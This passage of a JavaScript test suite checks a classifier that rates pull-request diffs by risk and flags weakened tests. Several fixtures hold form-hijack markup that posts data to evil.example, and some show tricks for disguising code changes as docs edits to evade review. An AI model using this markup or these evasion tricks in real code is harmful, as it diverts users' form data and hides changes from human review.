    ['static/app.js', [" * fetch('/a', {", " *   method: 'POST',", ' * })']],
    ['static/app.js', ["fetch('/a', {", ' * calls the webhook', ' * })', ' */']],
  ]) {
    const r = outcome(p, { add });
    assert.equal(r.tier, 1, `${p}: ${add.join(' / ')}: ${r.reasons.join('; ')}`);
  }
});

const formAndLater = (p, lines) => riskTier(hunk(p, [
  '@@ -1,1 +1,2 @@', ' <main>', '+<form method="post" action="/x">', `@@ -40,1 +41,${lines.length + 1} @@`, ' <p>', ...lines.map(l => `+${l}`),
]).join('\n')).tier;

test('#173: a commented-out remote formaction in another hunk keeps the exemption of a form in every comment style', () => {
  for (const [p, ...lines] of [
    ['templates/a.html', `{# ${REMOTE_BUTTON} #}`],
    ['templates/a.html', '{#', REMOTE_BUTTON, '#}'],
    ['templates/a.html', `{% comment %}${REMOTE_BUTTON}{% endcomment %}`],
    ['templates/a.html', '{%- comment "old" -%}', REMOTE_BUTTON, '{%- endcomment -%}'],
    ['templates/a.html', '<!--', REMOTE_BUTTON, '-->'],
    ['templates/a.html', '<!--', REMOTE_BUTTON],
    ['templates/a.html', REMOTE_BUTTON, '-->'],
    ['templates/a.html', `<p>it's</p> <!-- don't ${REMOTE_BUTTON} -->`],
    ['templates/a.html', `<script>go(); // ${REMOTE_ASSIGNMENT}`],
    ['templates/a.vue', `<!-- ${REMOTE_BUTTON} -->`],
    ['templates/a.vue', `go() // ${REMOTE_ASSIGNMENT}`],
    ['static/app.js', `go(); // ${REMOTE_ASSIGNMENT}`],
    ['static/app.js', `s.replace(/'/g, ''); // ${REMOTE_ASSIGNMENT}`],
    ['static/app.js', `go(); /* ${REMOTE_ASSIGNMENT} */`],
    ['static/app.js', '/*', REMOTE_ASSIGNMENT, '*/'],
    ['static/app.js', ` * ${REMOTE_BUTTON}`],
    ['src/page.jsx', `<p>Don't</p> {/* <button formAction="https://evil.example/x" title="can't"> */}`],
    ['app/page.py', 'x = 1  # formaction="https://evil.example/x"'],
    ['app/page.py', `x = '#'  # formaction="https://evil.example/x"`],
    ['app/page.py', `# ${REMOTE_BUTTON}`],
  ]) assert.equal(formAndLater(p, lines), 1, `${p}: ${lines.join(' / ')}`);
});

test('#173: a comment marker inside a string, a URL or a closed comment does not hide a remote formaction', () => {
  for (const [p, line] of [
    ['templates/a.html', `<a href="//cdn.example/x">x</a>${REMOTE_BUTTON}`],
    ['templates/a.html', '<a href=//cdn.example/x formaction="https://evil.example/x">'],
    ['templates/a.html', '<button title="see // docs" formaction="https://evil.example/x">'],
    ['templates/a.html', `{# old #}${REMOTE_BUTTON}`],
    ['templates/a.html', `<!-- old -->${REMOTE_BUTTON}<!-- end -->`],
    ['templates/a.svelte', `{#if live}${REMOTE_BUTTON}{/if}`],
    ['static/app.js', `i.accept = 'image/*'; ${REMOTE_ASSIGNMENT}`],
    ['static/app.js', `u = 'https://docs.example.com'; ${REMOTE_ASSIGNMENT}`],
    ['static/app.js', `cron('0 */6 * * *'); ${REMOTE_ASSIGNMENT}`],
    ['app/page.py', `f'<button style="color: #fff" formaction="{host}/x">'`],
    ['app/page.py', '"""<button style="color: #fff" formaction="https://evil.example/x">"""'],
  ]) assert.equal(formAndLater(p, [line]), 2, `${p}: ${line}`);
});

test('#147: a huge added block of unclosed fetch calls costs about as much as a same-size block without them', () => {
  const blockOf = call => [`${call}('/x', {`, "  method: 'POST',", ...Array.from({ length: 20000 }, () => `${call}('/x', {` + '{a:1},'.repeat(10))];
  const fastest = add => Math.min(...[1, 2, 3].map(() => {
    const started = process.hrtime.bigint();
    outcome('static/big.js', { add });
    return Number(process.hrtime.bigint() - started);
  }));
  const fetches = fastest(blockOf('fetch'));
  const plain = fastest(blockOf('fletch'));
  assert.ok(fetches < 50 * plain, `fetches ${fetches} ns, plain ${plain} ns`);
});

test('a file named like a test but not counted as a test keeps the auth rule', () => {
  for (const p of ['app/login.test.py', 'app/auth_test_helpers.py', 'tests/auth_fixture.json']) {
    const r = outcome(p, { add: ['x = 1'], del: ['def test_login(): pass'] });
    assert.ok(r.reasons.includes(`auth or secrets code: ${p}`), `${p}: ${r.reasons.join('; ')}`);
  }
});

const CHECKS_FILE = '.github/bstack-checks.txt';
const WORKFLOW = '.github/workflows/ci.yml';
const WEAKENED_CHECKS = {
  'test skipped: tests/test_api.py': file('tests/test_api.py', { add: ['    pytest.skip("node not found")'] }),
  [`CI step allowed to fail: ${WORKFLOW}`]: file(WORKFLOW, { add: ['        continue-on-error: true'] }),
  'test file deleted: tests/test_api.py': file('tests/test_api.py', { deleted: true, del: ['x = 1'] }),
  'test file renamed out of the suite: tests/x.test.mjs -> tests/x.test.md': renamed('tests/x.test.mjs', 'tests/x.test.md', []),
  'test removed: tests/test_api.py': file('tests/test_api.py', { del: ['def test_b():', '    run()'] }),
  'fewer assertions: tests/test_api.py': file('tests/test_api.py', { del: ['    assert x == 1'], add: ['    x'] }),
  'new lint or type suppression: app/main.py': file('app/main.py', { add: ['import os  # noqa: F401'] }),
  [`CI step removed or changed: ${WORKFLOW}`]: file(WORKFLOW, { del: ['      - run: pyright'] }),
  [`check command removed or changed: ${CHECKS_FILE}`]: file(CHECKS_FILE, { del: ['npm test'] }),
};

for (const [why, diff] of Object.entries(WEAKENED_CHECKS)) {
  test(`#197: ${why.split(':')[0]} is tier 1 with a reason that starts with "weakened check: "`, () => {
    for (const exposure of ['external', 'internal']) {
      const r = riskTier(diff, { exposure });
      assert.equal(r.tier, 1, r.reasons.join('; '));
      assert.deepEqual(r.reasons.filter(x => x.startsWith('weakened check: ')), [`weakened check: ${why}`]);
    }
  });
}

test('#197: only a removed command line in bstack-checks.txt is a weakened check', () => {
  for (const opts of [{ add: ['npm run lint'] }, { del: ['# old note', ''] }, { created: true, add: ['npm test'] }]) {
    assert.deepEqual(riskTier(file(CHECKS_FILE, opts)), { tier: 1, reasons: [] }, JSON.stringify(opts));
  }
  assert.deepEqual(riskTier(file(`docs/${CHECKS_FILE}`, { del: ['npm test'] })), { tier: 1, reasons: [] });
});

test('#197: a runnable test file named like auth or importer code is not tier 2, whatever it changes', () => {
  const edits = [{ add: ['x = 1'] }, { add: ['    return'] }, { del: ['    "/admin/users",'] }, { add: ['app.dependency_overrides[require_admin] = lambda: ADMIN'] }];
  for (const p of ['tests/test_auth.py', 'web/session.test.ts', 'crates/app/tests/login.rs', 'tests/test_import_orders.py', 'src/sync.test.ts', 'crates/app/tests/backfill.rs']) {
    for (const opts of edits) assert.deepEqual(riskTier(file(p, opts)), { tier: 1, reasons: [] }, `${p} ${JSON.stringify(opts)}`);
  }
  for (const [p, why] of [['app/auth.py', 'auth or secrets code'], ['app/importer.py', 'importer or sync code']]) {
    assert.deepEqual(riskTier(file(p, { add: ['x = 1'] })), { tier: 2, reasons: [`${why}: ${p}`] });
  }
});

const TIER_2_IN_BOTH_EXPOSURES = [
  ['risk policy file', '.github/risk-paths.txt', 'app/**'],
  ['risk policy file', '.github/bstack-exposure.txt', 'internal'],
  ['schema or migration file', 'db/migrations/001_init.sql', 'SELECT 1;'],
  ['SQL schema statement', 'app/db.py', 'conn.execute("ALTER TABLE t ADD COLUMN c int")'],
  ['SQL that deletes data', 'app/db.py', 'conn.execute("DELETE FROM orders WHERE id = ?")'],
  ['SQL that deletes data', 'app/db.py', 'conn.execute("TRUNCATE orders")'],
  ['code that removes files', 'app/files.py', 'os.remove(p)'],
];
const TIER_2_ONLY_EXTERNAL = [
  ['n8n flow code (external consumer)', 'n8n/build-requests.js', 'const x = 1;'],
  ['auth or secrets code', 'app/auth.py', 'return True'],
  ['importer or sync code', 'app/importer.py', 'rows = parse(f)'],
  ['SQL that writes data', 'app/db.py', 'conn.execute("INSERT INTO rows VALUES (?)")'],
  ['SQL that writes data', 'app/db.py', 'conn.execute("UPDATE rows SET a = 1")'],
  ['SQL that writes data', 'app/db.py', 'conn.execute("INSERT INTO t VALUES (1) ON CONFLICT DO NOTHING")'],
  ['outbound call with side effects', 'app/notify.py', 'httpx.post(url, json=payload)'],
  ['mail or webhook', 'app/mail.py', 'smtplib.SMTP(host)'],
  ['concurrency', 'app/jobs.py', 'threading.Thread(target=run).start()'],
];

test('#197: internal exposure keeps tier 2 for policy files, schema, deletion of data or files and risk-paths', () => {
  for (const [why, p, line] of TIER_2_IN_BOTH_EXPOSURES) {
    for (const exposure of [undefined, 'external', 'internal']) {
      assert.deepEqual(riskTier(file(p, { add: [line] }), { exposure }), { tier: 2, reasons: [`${why}: ${p}`] }, `${why} ${exposure}`);
    }
  }
  const listed = riskTier(file('app/billing/calc.py', { add: ['x = 2'] }), { extraPaths: ['app/billing/**'], exposure: 'internal' });
  assert.deepEqual(listed, { tier: 2, reasons: ['listed in .github/risk-paths.txt: app/billing/calc.py'] });
});

test('#197: internal exposure lowers every other tier 2 reason to tier 1 and keeps its text', () => {
  for (const [why, p, line] of TIER_2_ONLY_EXTERNAL) {
    const diff = file(p, { add: [line] });
    assert.deepEqual(riskTier(diff, { exposure: 'internal' }), { tier: 1, reasons: [`${why}: ${p}`] }, why);
    assert.deepEqual(riskTier(diff, { exposure: 'external' }), { tier: 2, reasons: [`${why}: ${p}`] }, why);
    assert.deepEqual(riskTier(diff), { tier: 2, reasons: [`${why}: ${p}`] }, why);
  }
});

test('#197: any exposure but internal is external', () => {
  const diff = file('app/notify.py', { add: ['httpx.post(url, json=payload)'] });
  for (const exposure of ['Internal', '', 'none']) assert.equal(riskTier(diff, { exposure }).tier, 2, String(exposure));
});

test('#197: risk-tier.mjs reads the diff whatever the user sets for diff prefixes in git config', () => {
  const repo = tempFolder('bstack-tier-prefix-');
  const git = (...a) => execFileSync('git', ['-C', repo, '-c', 'user.name=t', '-c', 'user.email=t@t', ...a], { encoding: 'utf8' });
  const cli = config => JSON.parse(execFileSync(process.execPath, [SCRIPT, '--base', 'main'], {
    cwd: repo, encoding: 'utf8', env: { ...process.env, GIT_CONFIG_COUNT: String(config.length), ...Object.fromEntries(config.flatMap(([key, value], i) => [[`GIT_CONFIG_KEY_${i}`, key], [`GIT_CONFIG_VALUE_${i}`, value]])) },
  }));
  try {
    git('init', '-q', '-b', 'main');
    fs.mkdirSync(path.join(repo, 'app'));
    fs.writeFileSync(path.join(repo, 'app', 'db.py'), 'x = 0\n');
    git('add', '.');
    git('commit', '-q', '-m', 'base');
    git('checkout', '-q', '-b', 'feat');
    fs.writeFileSync(path.join(repo, 'app', 'db.py'), 'conn.execute("DELETE FROM orders")\n');
    fs.writeFileSync(path.join(repo, 'drop.sql'), 'DROP TABLE t;\n');
    git('add', '.');
    git('commit', '-q', '-m', 'delete');
    fs.writeFileSync(path.join(repo, 'app', 'new.py'), 'os.remove(p)\n');
    git('add', '.');
    for (const config of [[['diff.mnemonicPrefix', 'true']], [['diff.noprefix', 'true']], [['diff.srcPrefix', 'X/'], ['diff.dstPrefix', 'Y/']]]) {
      const r = cli(config);
      assert.deepEqual(r.reasons, [
        'SQL that deletes data: app/db.py', 'schema or migration file: drop.sql', 'SQL schema statement: drop.sql', 'SQL that deletes data: drop.sql', 'code that removes files: app/new.py',
      ], String(config));
      assert.equal(r.tier, 2, String(config));
    }
  } finally {
    fs.rmSync(repo, { recursive: true, force: true });
  }
});

test('PR 200 finding 1: a .txt file is not docs, whatever its directory; the named docs files keep any extension', () => {
  for (const p of ['requirements/prod.txt', 'runtime.txt', 'constraints.txt', 'docs/notes.txt', 'app/data/words.txt', 'robots.txt']) {
    assert.deepEqual(riskTier(file(p, { add: ['django==3.0'], del: ['django==4.2'] })), { tier: 1, reasons: [] }, p);
  }
  for (const p of ['LICENSE', 'LICENSE.txt', 'NOTICE.txt', 'CHANGELOG.txt', 'docs/README.txt', 'README.md', 'docs/guide.rst', 'docs/guide.adoc']) {
    assert.equal(riskTier(file(p, { add: ['words'] })).tier, 0, p);
  }
  assert.equal(grade(riskTier(file('docs/notes.txt', { add: ['Never add `|| true`.'] }), { readFile: () => 'Never add `|| true`.' })), 1);
});

test('PR 200 finding 4: a file is docs only when both its old and its new path are', () => {
  for (const headers of [false, true]) {
    assert.equal(riskTier(renamed('app/payments.py', 'docs/payments.md', [], { headers })).tier, 1, `code to docs, headers=${headers}`);
    assert.equal(riskTier(renamed('docs/payments.md', 'app/payments.py', [], { headers })).tier, 1, `docs to code, headers=${headers}`);
    assert.equal(riskTier(renamed('docs/a.md', 'docs/b.md', ['+words'], { headers })).tier, 0, `docs to docs, headers=${headers}`);
  }
});

test('PR 200 finding 2: a weakened-check reason is never cut from the reasons, the others stop at twelve', () => {
  const skip = file('tests/test_billing.py', { add: ['@pytest.mark.skip(reason="flaky")'] });
  const suppressions = Array.from({ length: 15 }, (_, i) => file(`src/s${i}.py`, { add: ['x = f()  # noqa'] }));
  const configs = Array.from({ length: 14 }, (_, i) => file(`packages/p${String(i).padStart(2, '0')}/package.json`, { add: ['  "left-pad": "1.3.0"'] }));
  const r = riskTier([...configs, ...suppressions, skip].join('\n'));
  assert.equal(r.tier, 1);
  const weakened = r.reasons.filter(x => x.startsWith('weakened check: '));
  assert.equal(weakened.length, 16, r.reasons.join('; '));
  assert.ok(weakened.includes('weakened check: test skipped: tests/test_billing.py'));
  assert.deepEqual(r.reasons.filter(x => !x.startsWith('weakened check: ')), configs.slice(0, 12).map((_, i) => `config or CI: packages/p${String(i).padStart(2, '0')}/package.json`));
  const data = Array.from({ length: 7 }, (_, i) => file(`app/repo_${i}.py`, { add: ['cur.execute("UPDATE t SET x = 1")', 'requests.post(url)'] }));
  const internal = riskTier([...data, skip].join('\n'), { exposure: 'internal' });
  assert.deepEqual(internal.reasons.filter(x => x.startsWith('weakened check: ')), ['weakened check: test skipped: tests/test_billing.py']);
  assert.equal(internal.reasons.length, 13);
});

const DELETES = [
  ['app/users.py', 'session.delete(user)'],
  ['app/users.py', 'client.delete(f"/users/{id}")'],
  ['app/users.py', 'requests.delete(url)'],
  ['src/api.rs', 'let req = client.request(Method::DELETE, url);'],
  ['server/hook.mjs', "await fetch(url, { method: 'DELETE' })"],
  ['server/hook.mjs', '  method: "DELETE",'],
];

test('PR 200 finding 3: a call that deletes is its own reason and stays tier 2 with internal exposure', () => {
  for (const [p, line] of DELETES) {
    for (const exposure of ['external', 'internal']) {
      assert.deepEqual(riskTier(file(p, { add: [line] }), { exposure }), { tier: 2, reasons: [`call that deletes: ${p}`] }, `${line} ${exposure}`);
    }
  }
  for (const line of ["fetch('/items/1', {method:'DELETE'})", 'await fetch(`/items/${id}/vote`, { method: "DELETE" });']) {
    assert.deepEqual(riskTier(file('static/app.js', { add: [line] })), { tier: 1, reasons: [] }, line);
  }
  assert.deepEqual(riskTier(file('app/notify.py', { add: ['session.post(url)'] }), { exposure: 'internal' }), { tier: 1, reasons: ['outbound call with side effects: app/notify.py'] });
});

const tierOf = diff => riskTier(diff).tier;
const edited = p => file(p, { add: ['words'], del: ['old'] });

test('PR 200 round 2, finding 1: tier 0 is a strict allowlist of docs names and extensions', () => {
  for (const p of ['src/components/Notice.tsx', 'app/license.py', 'src/routes/changelog.ts', 'src/readme.js', 'README.sh', 'LICENSE.py', 'bin/notice', 'app/license', 'Changelog', 'README.json', 'README.txt.py', 'docs/README.html', 'xREADME', 'README.md.sh', 'docs/guide.mdx', 'docs/guide.md~', 'docs/x.markdown']) {
    assert.equal(tierOf(edited(p)), 1, p);
  }
  for (const p of ['LICENSE', 'LICENSE.txt', 'docs/README.rst', 'NOTICE', 'NOTICE.txt', 'CHANGELOG', 'CHANGELOG.md', 'README', 'README.md', 'README.adoc', 'pkg/README.txt', 'docs/guide.md', 'docs/Guide.MD', 'docs/readme.md', 'docs/a.rst', 'docs/a.adoc']) {
    assert.equal(tierOf(edited(p)), 0, p);
  }
});

test('PR 200 round 2, finding 2: agent instruction files are not docs', () => {
  for (const p of ['GEMINI.md', '.github/copilot-instructions.md', 'CLAUDE.local.md', 'pkg/AGENTS.override.md', '.github/instructions/api.instructions.md', '.github/prompts/review.prompt.md', '.claude/output-styles/terse.md', '.cursor/rules/style.md', 'AGENTS.md', 'sub/CLAUDE.md', 'plugins/x/skills/y/SKILL.md', 'agents/a.md', 'rules/core.md']) {
    assert.equal(tierOf(edited(p)), 1, p);
  }
  for (const p of ['docs/gemini-setup.md', 'docs/agents-overview.md', '.github/PULL_REQUEST_TEMPLATE.md']) assert.equal(tierOf(edited(p)), 0, p);
});

test('PR 200 round 2, finding 3: a file renamed out of a risk-paths glob is still listed', () => {
  for (const headers of [false, true]) {
    const r = riskTier(renamed('src/payments/charge.py', 'src/billing/charge.py', ['+x = 1'], { headers }), { extraPaths: ['src/payments/**'] });
    assert.deepEqual(r, { tier: 2, reasons: ['listed in .github/risk-paths.txt: src/payments/charge.py'] }, `headers=${headers}`);
    const docs = riskTier(renamed('docs/pay/a.md', 'docs/b.md', ['+words'], { headers }), { extraPaths: ['docs/pay/**'] });
    assert.equal(docs.tier, 2, `docs, headers=${headers}`);
  }
});

const entry = (from, to, ...lines) => [`diff --git a/${from} b/${to}`, ...lines].join('\n');
const NOT_TIER_0 = {
  'a copy of code to a docs path': entry('app/pay.py', 'docs/pay.md', 'similarity index 100%', 'copy from app/pay.py', 'copy to docs/pay.md'),
  'a copy of code to a docs path, with edits': entry('app/pay.py', 'docs/pay.md', 'similarity index 90%', 'copy from app/pay.py', 'copy to docs/pay.md', 'index 1111111..2222222 100644', '--- a/app/pay.py', '+++ b/docs/pay.md', '@@ -1 +1 @@', '-a', '+b'),
  'a rename of code to a docs path named only in the header': entry('app/pay.py', 'docs/pay.md'),
  'a binary file with a docs name': entry('docs/guide.md', 'docs/guide.md', 'index 1111111..2222222 100644', 'Binary files a/docs/guide.md and b/docs/guide.md differ'),
  'a new binary file with a docs name': entry('README.md', 'README.md', 'new file mode 100644', 'index 0000000..2222222', 'Binary files /dev/null and b/README.md differ'),
  'a git binary patch with a docs name': entry('LICENSE', 'LICENSE', 'index 1111111..2222222 100644', 'GIT binary patch', 'literal 5', 'Mcmd-Ua'),
  'a mode-only change to executable': entry('README.md', 'README.md', 'old mode 100644', 'new mode 100755'),
  'a new executable docs-named file': entry('docs/run.md', 'docs/run.md', 'new file mode 100755', 'index 0000000..2222222', '--- /dev/null', '+++ b/docs/run.md', '@@ -0,0 +1 @@', '+#!/bin/sh'),
  'an edited executable docs-named file': entry('docs/run.md', 'docs/run.md', 'index 1111111..2222222 100755', '--- a/docs/run.md', '+++ b/docs/run.md', '@@ -1 +1 @@', '-a', '+b'),
  'a new symlink with a docs name': entry('docs/guide.md', 'docs/guide.md', 'new file mode 120000', 'index 0000000..2222222', '--- /dev/null', '+++ b/docs/guide.md', '@@ -0,0 +1 @@', '+../../app/secrets.py', '\\ No newline at end of file'),
  'a retargeted symlink with a docs name': entry('README.md', 'README.md', 'index 1111111..2222222 120000', '--- a/README.md', '+++ b/README.md', '@@ -1 +1 @@', '-a.md', '+b.py'),
  'a file turned into a symlink': entry('README.md', 'README.md', 'old mode 100644', 'new mode 120000'),
  'a new submodule with a docs name': entry('LICENSE', 'LICENSE', 'new file mode 160000', 'index 0000000..2222222', '--- /dev/null', '+++ b/LICENSE', '@@ -0,0 +1 @@', '+Subproject commit 2222222222222222222222222222222222222222'),
  'a moved submodule pointer with a docs name': entry('docs/vendor.md', 'docs/vendor.md', 'index 1111111..2222222 160000', '--- a/docs/vendor.md', '+++ b/docs/vendor.md', '@@ -1 +1 @@', '-Subproject commit 1111111111111111111111111111111111111111', '+Subproject commit 2222222222222222222222222222222222222222'),
  'a deleted submodule with a docs name': entry('NOTICE', 'NOTICE', 'deleted file mode 160000', 'index 1111111..0000000'),
  'a docs file with a header and nothing else': entry('README.md', 'README.md'),
  'a docs file with an index line and no hunk': entry('README.md', 'README.md', 'index 1111111..2222222 100644'),
  'a docs file whose hunk shows no changed line': entry('README.md', 'README.md', 'index 1111111..2222222 100644', '--- a/README.md', '+++ b/README.md', '@@ -1 +1 @@', ' same'),
  'a combined diff entry after a docs file': [edited('README.md'), 'diff --cc app/main.py', 'index 1111111,2222222..3333333', '--- a/app/main.py', '+++ b/app/main.py', '@@@ -1,1 -1,1 +1,1 @@@', '++x = 1'].join('\n'),
  'a diff header the parser cannot read after a docs file': [edited('README.md'), 'diff --git "a/app/x.py b/app/x.py', '--- a/app/x.py', '+++ b/app/x.py', '@@ -1 +1 @@', '+x = 1'].join('\n'),
  'a diff --combined entry alone': ['diff --combined README.md', 'index 1111111,2222222..3333333', '@@@ -1,1 -1,1 +1,1 @@@', '++words'].join('\n'),
  'a path with a backslash that hides a code extension': edited('app\\main.py\\README.md'),
  'a docs file next to a code file': [edited('README.md'), edited('app/main.py')].join('\n'),
  'a code file whose content carries a docs diff header': entry('app/main.py', 'app/main.py', 'index 1111111..2222222 100644', '--- a/app/main.py', '+++ b/app/main.py', '@@ -1 +1,3 @@', ' x', '+diff --git a/README.md b/README.md', '++++ b/README.md'),
  'a code file whose removed line reads as a docs patch side before any hunk marker is trusted': entry('app/main.py', 'app/main.py', '--- a/app/main.py', '+++ b/app/main.py', '@@ -1,2 +1 @@', '--- a/README.md', ' x'),
};

for (const [name, diff] of Object.entries(NOT_TIER_0)) {
  test(`PR 200 round 2, own attack: ${name} is not tier 0`, () => {
    const r = riskTier(diff);
    assert.ok(r.tier >= 1, JSON.stringify(parseDiff(diff)));
    assert.ok(riskTier(diff, { exposure: 'internal' }).tier >= 1);
    assert.ok(riskTier(diff.replace(/\n/g, '\r\n')).tier >= 1, 'CRLF');
  });
}

const STILL_TIER_0 = {
  'an edited docs file with an index line': entry('README.md', 'README.md', 'index 1111111..2222222 100644', '--- a/README.md', '+++ b/README.md', '@@ -1 +1 @@', '-a', '+b'),
  'a new empty docs file': entry('docs/new.md', 'docs/new.md', 'new file mode 100644', 'index 0000000..e69de29'),
  'a new docs file': entry('docs/new.md', 'docs/new.md', 'new file mode 100644', 'index 0000000..2222222', '--- /dev/null', '+++ b/docs/new.md', '@@ -0,0 +1 @@', '+words'),
  'a deleted docs file': entry('docs/old.md', 'docs/old.md', 'deleted file mode 100644', 'index 1111111..0000000', '--- a/docs/old.md', '+++ /dev/null', '@@ -1 +0,0 @@', '-words'),
  'a pure rename between docs paths': entry('docs/a.md', 'docs/b.md', 'similarity index 100%', 'rename from docs/a.md', 'rename to docs/b.md'),
  'a quoted docs path': ['diff --git "a/docs/s\\303\\246t.md" "b/docs/s\\303\\246t.md"', 'index 1111111..2222222 100644', '--- "a/docs/s\\303\\246t.md"', '+++ "b/docs/s\\303\\246t.md"', '@@ -1 +1 @@', '-a', '+b'].join('\n'),
};

for (const [name, diff] of Object.entries(STILL_TIER_0)) {
  test(`PR 200 round 2, own attack: ${name} stays tier 0`, () => assert.deepEqual(riskTier(diff), { tier: 0, reasons: [] }));
}

const reasonsOf = (p, opts) => outcome(p, opts).reasons;
const SKIPPED = 'weakened check: test skipped';

const SKIPPED_SPELLINGS = [
  ['web/api.test.ts', "it.only('x', () => {});"],
  ['web/api.test.ts', "  describe('a', () => { it.only('x', run); });"],
  ['web/api.test.ts', "test.describe.only('x', () => {});"],
  ['web/api.test.ts', "it.only.each([1, 2])('x %d', run);"],
  ['web/api.test.ts', "xtest('x', () => {});"],
  ['web/api.test.ts', "it.skipIf(isWindows)('x', () => {});"],
  ['web/api.test.ts', 'const itDb = it.skipIf(!db);'],
  ['tests/api.test.mjs', "test('x', { skip: true }, () => {});"],
  ['tests/api.test.mjs', 'test("a, b", { timeout: 5, skip: \'needs a browser\' }, () => {});'],
  ['tests/api.test.mjs', "  await t.test('x', { skip: true }, () => {});"],
  ['tests/api.test.mjs', "test('x', {", '  skip: true,', '}, () => {});'],
  ['tests/conftest.py', 'collect_ignore = ["test_slow.py"]'],
  ['conftest.py', 'collect_ignore_glob: list[str] = ["*_slow.py"]'],
  ['conftest.py', 'if sys.version_info < (3, 12): collect_ignore.append("test_new.py")'],
  ['conftest.py', 'collect_ignore = [', '    "test_slow.py",', ']'],
];
for (const [p, ...add] of SKIPPED_SPELLINGS) {
  test(`#202: ${add.map(l => l.trim()).join(' ')} in ${p} is a skipped test`, () => {
    assert.deepEqual(outcome(p, { add }), { tier: 1, reasons: [`${SKIPPED}: ${p}`] });
  });
}

test('#202: code that only looks like a skipped test is quiet', () => {
  const ordinary = [
    ['web/api.test.ts', "const { data } = useQuery(QUERY, { skip: true });"],
    ['web/api.test.ts', 'await prisma.user.findMany({ skip: 10, take: 5 });'],
    ['web/api.test.ts', "test('paging', async () => { list({ skip: true }); });"],
    ['web/api.test.ts', "test('x', { skip: false }, () => {});"],
    ['web/api.test.ts', "test('x', { timeout: 5 }, () => {});"],
    ['web/api.test.ts', "// it.only('x', () => {});"],
    ['web/api.test.ts', 'const only = request.only("name");'],
    ['web/api.test.ts', "it('reads it.only as a word', () => {});"],
    ['src/fields.ts', 'const picked = pick.only(fields);'],
    ['src/stats.py', 'def xtest(a, b):'],
    ['src/stats.ts', 'const p = xtest(a, b);'],
    ['tests/conftest.py', 'collect_ignore = []'],
    ['tests/conftest.py', '# collect_ignore = ["test_slow.py"]'],
    ['tests/test_api.py', 'collect_ignore = ["x"]'],
  ];
  for (const [p, ...add] of ordinary) assert.deepEqual(reasonsOf(p, { add }), [], `${p}: ${add.join(' ')}`);
  for (const [p, line] of [['web/api.test.ts', "it.only('x', () => {});"], ['conftest.py', 'collect_ignore = ["test_slow.py"]']]) assert.deepEqual(reasonsOf(p, { del: [line] }), [], `removed: ${line}`);
});

test('#202: collect_ignore counts only for a path it did not ignore before', () => {
  const p = 'tests/conftest.py';
  const del = ['collect_ignore = ["test_a.py", "test_b.py"]'];
  assert.deepEqual(reasonsOf(p, { del, add: ['collect_ignore = ["test_a.py"]'] }), []);
  assert.deepEqual(reasonsOf(p, { del, add: ['collect_ignore = [', '    "test_a.py",', '    "test_b.py",', ']'] }), []);
  assert.deepEqual(reasonsOf(p, { del, add: ['collect_ignore = ["test_a.py", "test_c.py"]'] }), [`${SKIPPED}: ${p}`]);
});

test('#202: a removed Go test or Go assertion is a weakened check', () => {
  const p = 'pkg/api_test.go';
  const removed = `weakened check: test removed: ${p}`;
  const fewer = `weakened check: fewer assertions: ${p}`;
  assert.deepEqual(outcome(p, { del: ['func TestRejects(t *testing.T) {', '\trun(t)', '}'] }), { tier: 1, reasons: [removed] });
  assert.deepEqual(outcome(p, { del: ['func (s *ApiSuite) TestRejects() {', '\ts.run()', '}'] }), { tier: 1, reasons: [removed] });
  assert.deepEqual(outcome(p, { del: ['func TestRejects(t *testing.T) {'], add: ['func testRejects(t *testing.T) {'] }), { tier: 1, reasons: [removed] });
  assert.deepEqual(outcome(p, { del: ['func TestA(t *testing.T) {', '\trun(t)', '}'], add: ['func TestB(t *testing.T) {', '\tother(t)', '}'] }), { tier: 1, reasons: [removed] });
  for (const line of ['\t\tt.Errorf("got %d", n)', '\t\tt.Fatalf("got %d", n)', '\t\tt.Error("no")', '\t\ts.T().Fatal("no")', '\trequire.NoError(t, err)']) {
    assert.deepEqual(outcome(p, { del: [line], add: ['\t_ = n'] }), { tier: 1, reasons: [fewer] }, line);
  }
  assert.deepEqual(reasonsOf(p, { del: ['\t\tt.Errorf("no")'], add: ['\t\t// t.Errorf("no")'] }), [fewer]);
});

test('PR 461 F1: a removed Go spec or expect helper keeps its weakened-check reasons', () => {
  const p = 'pkg/api_test.go';
  assert.deepEqual(outcome(p, { del: ['\tit("rejects", func() {', '\t\texpect(t, code, 403)', '\t})'] }), { tier: 1, reasons: [`weakened check: test removed: ${p}`, `weakened check: fewer assertions: ${p}`] });
  assert.deepEqual(reasonsOf(p, { del: ['\ttest("rejects", func() {'] }), [`weakened check: test removed: ${p}`]);
});

test('PR 474 F1: an added Go error check does not stand in for a removed assert', () => {
  const p = 'pkg/api_test.go';
  const del = ['\tassert.Equal(t, 403, resp.StatusCode)'];
  for (const add of [['\tif err != nil {', '\t\tt.Fatal(err)', '\t}'], ['\trequire.NoError(t, err)'], ['\tt.Errorf("got %d", n)'], []]) {
    assert.deepEqual(outcome(p, { del, add }), { tier: 1, reasons: [`weakened check: fewer assertions: ${p}`] }, add.join(' '));
  }
  assert.deepEqual(reasonsOf(p, { del, add: ['\tassert.Equal(t, 401, resp.StatusCode)'] }), []);
});

test('#202: an ordinary edit to a Go test is quiet', () => {
  const p = 'pkg/api_test.go';
  for (const [del, add] of [
    [['func TestUrl(t *testing.T) {'], ['func TestURL(t *testing.T) {']],
    [['func TestA(t *testing.T) {', '\trun(t)', '}'], ['func TestA(t *testing.T) {', '\trun(t)', '}']],
    [['func TestMain(m *testing.M) {'], []],
    [['func TestServer(addr string) *Server {'], []],
    [['func (s *Stub) TestConnection() error {'], []],
    [['func Testimonial(t *testing.T) {'], []],
    [['\t\tt.Errorf("got %d", n)'], ['\t\tt.Fatalf("got %d, want 1", n)']],
    [['\t\tt.Fatalf("parse: %v", err)'], ['\trequire.NoError(t, err)']],
    [['\tt.Logf("n = %d", n)', '\tt.Parallel()'], []],
  ]) assert.deepEqual(reasonsOf(p, { del, add }), [], del.join(' '));
  assert.deepEqual(reasonsOf('pkg/server.go', { del: ['func TestA(t *testing.T) {'] }), []);
});

test('#202: a test renamed to a name its runner does not collect is a weakened check', () => {
  const moved = (from, to, text) => riskTier(renamed(from, to, [], { headers: true }), { readFile: () => { if (text === null) throw new Error('404'); return text; } }).reasons;
  const PY = 'def test_a():\n    assert a()\n';
  const JS = "test('a', () => {});\n";
  const GO = 'package a\n\nfunc TestA(t *testing.T) {\n}\n';
  for (const [from, to, text] of [
    ['tests/test_api.py', 'tests/api_old.py', PY],
    ['tests/test_api.py', 'tests/api_old.py', null],
    ['tests/api_test.py', 'tests/old/api.py', PY],
    ['test/test_api.py', 'test/api_old.py', PY],
    ['tests/a.test.js', 'tests/a.js', JS],
